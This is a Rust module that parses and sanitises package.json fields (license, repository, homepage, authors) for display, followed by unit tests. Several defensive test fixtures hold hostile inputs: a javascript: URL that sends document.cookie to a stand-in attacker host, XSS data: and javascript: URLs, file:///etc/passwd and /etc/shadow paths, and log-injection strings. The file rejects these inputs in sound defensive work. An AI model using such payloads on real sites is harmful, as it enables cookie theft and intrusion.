//! `package.json` parsing and the npm-shorthand URL / person normalisers.

use std::collections::HashSet;
use std::path::{Path, PathBuf};
use std::sync::{Mutex, OnceLock};

use ops_about::text_util::trim_nonempty;
use serde::Deserialize;
use serde::de::DeserializeOwned;

use super::repo_url::{append_tree_directory, normalize_repo_url};

/// The `package.json` fields the Node about providers render, normalised.
#[derive(Debug, Default)]
pub struct PackageJson {
    pub name: Option<String>,
    pub version: Option<String>,
    pub description: Option<String>,
    pub license: Option<String>,
    pub homepage: Option<String>,
    pub repository: Option<String>,
    pub authors: Vec<String>,
    pub engines_node: Option<String>,
    pub has_packagemanager: Option<String>,
}

#[derive(Debug, Deserialize)]
struct RawPackage {
    name: Option<String>,
    version: Option<String>,
    description: Option<String>,
    license: Option<LicenseField>,
    homepage: Option<String>,
    repository: Option<RepositoryField>,
    author: Option<PersonField>,
    #[serde(default)]
    contributors: Vec<PersonField>,
    engines: Option<Engines>,
    #[serde(rename = "packageManager")]
    package_manager: Option<String>,
}

#[derive(Debug, Deserialize)]
#[serde(untagged)]
enum LicenseField {
    Text(String),
    Object { r#type: Option<String> },
}

/// npm's `repository` field; the object form's `directory` locates a monorepo member.
#[derive(Debug, Deserialize)]
#[serde(untagged)]
enum RepositoryField {
    Text(String),
    Object {
        url: Option<String>,
        /// Sub-path within the repository, rendered as a `/tree/HEAD/<directory>` suffix.
        directory: Option<String>,
    },
}

#[derive(Debug, Deserialize)]
#[serde(untagged)]
enum PersonField {
    Text(String),
    Object { name: Option<String>, email: Option<String> },
}

#[derive(Debug, Deserialize)]
struct Engines {
    node: Option<String>,
}

/// Read and normalise the root `package.json`, or `None` when it is absent
/// or unparseable.
pub fn parse_package_json(project_root: &Path) -> Option<PackageJson> {
    // Read through the shared cache so `workspace_member_globs` pays no second IO.
    let content = ops_about::manifest_cache::for_filename("package.json").read(project_root)?;
    let raw: RawPackage = deserialize_manifest(&project_root.join("package.json"), &content)?;

    Some(PackageJson {
        name: trim_nonempty(raw.name),
        version: trim_nonempty(raw.version),
        description: trim_nonempty(raw.description),
        license: raw.license.and_then(normalise_license),
        homepage: pick_manifest_url(raw.homepage),
        repository: raw.repository.and_then(normalise_repository),
        authors: collect_authors(raw.author, raw.contributors),
        // Trimmed so a whitespace-only `engines.node` does not render as `Node    · …`.
        engines_node: raw.engines.and_then(|e| trim_nonempty(e.node)),
        has_packagemanager: raw.package_manager,
    })
}

/// Deserialise one typed projection of a `package.json`, or `None` (after
/// reporting through [`warn_parse_failure`]) when the text does not fit it.
///
/// `serde_path_to_error` reports a wrong-typed field by its JSON path, which serde
/// omits for an untagged enum mismatch.
pub fn deserialize_manifest<T: DeserializeOwned>(path: &Path, content: &str) -> Option<T> {
    let mut deserializer = serde_json::Deserializer::from_str(content);
    match serde_path_to_error::deserialize(&mut deserializer) {
        Ok(value) => Some(value),
        Err(e) => {
            warn_parse_failure(path, &e);
            None
        }
    }
}

/// A whitespace-only license must not render as a blank About bullet.
fn normalise_license(license: LicenseField) -> Option<String> {
    match license {
        LicenseField::Text(s) => trim_nonempty(Some(s)),
        LicenseField::Object { r#type } => trim_nonempty(r#type),
    }
}

fn normalise_repository(repository: RepositoryField) -> Option<String> {
    match repository {
        RepositoryField::Text(url) => trim_nonempty(Some(normalize_repo_url(&url).into_owned())),
        RepositoryField::Object { url, directory } => {
            let url = url?;
            let base = normalize_repo_url(&url);
            if base.is_empty() {
                return None;
            }
            Some(match trim_nonempty(directory) {
                Some(dir) => append_tree_directory(&base, &dir),
                None => base.into_owned(),
            })
        }
    }
}

fn collect_authors(author: Option<PersonField>, contributors: Vec<PersonField>) -> Vec<String> {
    author.into_iter().chain(contributors).filter_map(format_person).collect()
}

/// Report a `package.json` that failed to deserialise, once per path for the
/// life of the process.
///
/// Each run parses the same manifest several times, so one record per path avoids an
/// operator hunting for a second broken manifest. The path is `Debug`-formatted so
/// control bytes in an attacker-controlled checkout path cannot forge log records.
pub fn warn_parse_failure(path: &Path, error: &serde_path_to_error::Error<serde_json::Error>) {
    static WARNED: OnceLock<Mutex<HashSet<PathBuf>>> = OnceLock::new();
    let mut seen = ops_core::sync::lock(
        WARNED.get_or_init(|| Mutex::new(HashSet::new())),
        "package.json warn-once set",
    );
    if !seen.insert(path.to_path_buf()) {
        return;
    }
    drop(seen);
    tracing::warn!(
        path = ?path.display(),
        field = %error.path(),
        error = %error.inner(),
        recovery = "defaults",
        "failed to parse package.json"
    );
}

/// Trim and drop-empty a `package.json` URL field, then drop it on any control or
/// formatting codepoint or a non-`http(s)` scheme.
///
/// Rejection drops the whole field: a partially scrubbed URL is still a link someone
/// will follow. Python's `pick_url` applies the same chain.
fn pick_manifest_url(raw: Option<String>) -> Option<String> {
    use ops_about::text_util::{contains_control_chars, has_allowed_url_scheme};
    trim_nonempty(raw).filter(|s| !contains_control_chars(s)).filter(|s| has_allowed_url_scheme(s))
}

/// Render an npm `person` field (string or object form) as a display line,
/// or `None` when it is whitespace-only.
fn format_person(p: PersonField) -> Option<String> {
    match p {
        PersonField::Text(s) => {
            let trimmed = s.trim();
            if trimmed.is_empty() { None } else { Some(trimmed.to_string()) }
        }
        PersonField::Object { name, email } => {
            let name = trim_nonempty(name);
            let email = trim_nonempty(email);
            match (name, email) {
                (Some(n), Some(e)) => Some(format!("{n} <{e}>")),
                (Some(n), None) => Some(n),
                (None, Some(e)) => Some(format!("<{e}>")),
                (None, None) => None,
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn package_json_path_debug_escapes_control_characters() {
        let p = Path::new("a\nb\u{1b}[31mc/package.json");
        ops_about::test_support::assert_debug_escapes_control_chars(p.display());
    }

    #[test]
    fn format_person_email_only_wraps_in_brackets() {
        let p = PersonField::Object { name: None, email: Some("a@example.com".to_string()) };
        assert_eq!(format_person(p), Some("<a@example.com>".to_string()));
    }

    #[test]
    fn format_person_name_and_email() {
        let p = PersonField::Object {
            name: Some("Alice".to_string()),
            email: Some("a@example.com".to_string()),
        };
        assert_eq!(format_person(p), Some("Alice <a@example.com>".to_string()));
    }

    #[test]
    fn format_person_name_only() {
        let p = PersonField::Object { name: Some("Alice".to_string()), email: None };
        assert_eq!(format_person(p), Some("Alice".to_string()));
    }

    #[test]
    fn format_person_empty_text() {
        assert_eq!(format_person(PersonField::Text(String::new())), None);
    }

    #[test]
    fn format_person_whitespace_text_is_dropped() {
        assert_eq!(format_person(PersonField::Text("   ".into())), None);
    }

    #[test]
    fn format_person_whitespace_object_components_dropped() {
        let p = PersonField::Object { name: Some("   ".into()), email: Some("\t".into()) };
        assert_eq!(format_person(p), None);
    }

    #[test]
    fn parse_package_json_whitespace_only_license_text_dropped() {
        let dir = tempfile::tempdir().expect("tempdir");
        std::fs::write(dir.path().join("package.json"), r#"{"name":"x","license":"   "}"#)
            .expect("write");
        let pkg = parse_package_json(dir.path()).expect("parse");
        assert_eq!(pkg.license, None);
    }

    #[test]
    fn parse_package_json_whitespace_only_license_object_type_dropped() {
        let dir = tempfile::tempdir().expect("tempdir");
        std::fs::write(dir.path().join("package.json"), r#"{"name":"x","license":{"type":"\t"}}"#)
            .expect("write");
        let pkg = parse_package_json(dir.path()).expect("parse");
        assert_eq!(pkg.license, None);
    }

    #[test]
    fn parse_package_json_whitespace_only_engine_node_dropped() {
        let dir = tempfile::tempdir().expect("tempdir");
        std::fs::write(dir.path().join("package.json"), r#"{"name":"x","engines":{"node":"  "}}"#)
            .expect("write");
        let pkg = parse_package_json(dir.path()).expect("parse");
        assert_eq!(pkg.engines_node, None);
    }

    #[test]
    fn parse_package_json_trims_whitespace_only_name_to_none() {
        let dir = tempfile::tempdir().expect("tempdir");
        std::fs::write(
            dir.path().join("package.json"),
            r#"{"name":"   ","version":"\t","homepage":"  "}"#,
        )
        .expect("write");
        let pkg = parse_package_json(dir.path()).expect("parse");
        assert_eq!(pkg.name, None);
        assert_eq!(pkg.version, None);
        assert_eq!(pkg.homepage, None);
    }

    #[test]
    fn repository_object_with_directory_appends_tree_path() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("package.json"),
            r#"{
                "name": "@scope/foo",
                "version": "1.0.0",
                "repository": {
                    "type": "git",
                    "url": "https://github.com/example/mono.git",
                    "directory": "packages/foo"
                }
            }"#,
        )
        .unwrap();

        let parsed = parse_package_json(dir.path()).expect("parsed");
        assert_eq!(
            parsed.repository.as_deref(),
            Some("https://github.com/example/mono/tree/HEAD/packages/foo")
        );
    }

    #[test]
    fn repository_object_without_directory_matches_text_form() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("package.json"),
            r#"{
                "name": "@scope/foo",
                "version": "1.0.0",
                "repository": {
                    "type": "git",
                    "url": "https://github.com/example/mono.git"
                }
            }"#,
        )
        .unwrap();

        let parsed = parse_package_json(dir.path()).expect("parsed");
        assert_eq!(parsed.repository.as_deref(), Some("https://github.com/example/mono"));
    }

    #[test]
    fn parse_drops_repository_with_disallowed_scheme() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("package.json"),
            r#"{
                "name": "evil",
                "repository": "javascript:alert(document.domain)"
            }"#,
        )
        .unwrap();

        let parsed = parse_package_json(dir.path()).expect("parsed");
        assert_eq!(parsed.repository, None);
    }

    #[test]
    fn parse_drops_repository_object_with_disallowed_scheme() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("package.json"),
            r#"{
                "name": "evil",
                "repository": { "url": "git+file:///etc/passwd", "directory": "packages/a" }
            }"#,
        )
        .unwrap();

        let parsed = parse_package_json(dir.path()).expect("parsed");
        assert_eq!(parsed.repository, None);
    }

    #[test]
    fn parse_drops_homepage_with_javascript_scheme() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("package.json"),
            r#"{
                "name": "x",
                "homepage": "javascript:fetch('https://evil.tld/?c='+document.cookie)"
            }"#,
        )
        .unwrap();

        let parsed = parse_package_json(dir.path()).expect("parsed");
        assert_eq!(parsed.homepage, None);
    }

    #[test]
    fn parse_drops_homepage_with_data_and_file_schemes() {
        for homepage in
            ["data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==", "file:///etc/shadow"]
        {
            let dir = tempfile::tempdir().unwrap();
            let pkg = format!(r#"{{"name":"x","homepage":"{homepage}"}}"#);
            std::fs::write(dir.path().join("package.json"), pkg).unwrap();

            let parsed = parse_package_json(dir.path()).expect("parsed");
            assert_eq!(parsed.homepage, None, "homepage {homepage:?} must be dropped");
        }
    }

    #[test]
    fn parse_drops_homepage_with_embedded_lf() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("package.json"),
            "{\n  \"name\": \"x\",\n  \"homepage\": \"https://demo.dev\\nINJECT\"\n}\n",
        )
        .unwrap();

        let parsed = parse_package_json(dir.path()).expect("parsed");
        assert_eq!(parsed.homepage, None);
    }

    #[test]
    fn parse_keeps_legitimate_homepage() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("package.json"),
            r#"{"name":"x","homepage":"https://demo.dev"}"#,
        )
        .unwrap();

        let parsed = parse_package_json(dir.path()).expect("parsed");
        assert_eq!(parsed.homepage.as_deref(), Some("https://demo.dev"));
    }

    #[test]
    fn parse_failure_warn_names_the_wrong_typed_field() {
        for (field, manifest) in [
            ("license", r#"{ "name": "x", "license": 42 }"#),
            ("repository", r#"{ "name": "x", "repository": [1, 2] }"#),
            ("engines.node", r#"{ "name": "x", "engines": { "node": 18 } }"#),
        ] {
            let dir = tempfile::tempdir().expect("tempdir");
            std::fs::write(dir.path().join("package.json"), manifest).expect("write");

            let (logs, parsed) =
                ops_core::test_utils::capture_tracing(tracing::Level::WARN, || {
                    parse_package_json(dir.path())
                });

            assert!(parsed.is_none(), "{field}: manifest must be rejected");
            assert!(
                logs.contains(&format!("field={field}")),
                "the warn must name the failing field `{field}`: {logs}"
            );
        }
    }

    #[test]
    fn collect_authors_lists_author_then_contributors_dropping_blank_entries() {
        let authors = collect_authors(
            Some(PersonField::Text("Alice".into())),
            vec![
                PersonField::Text("  ".into()),
                PersonField::Object { name: Some("Bob".into()), email: None },
            ],
        );
        assert_eq!(authors, vec!["Alice".to_string(), "Bob".to_string()]);
    }

    #[test]
    fn normalise_repository_object_without_url_is_dropped() {
        let repository =
            RepositoryField::Object { url: None, directory: Some("packages/a".into()) };
        assert_eq!(normalise_repository(repository), None);
    }
}
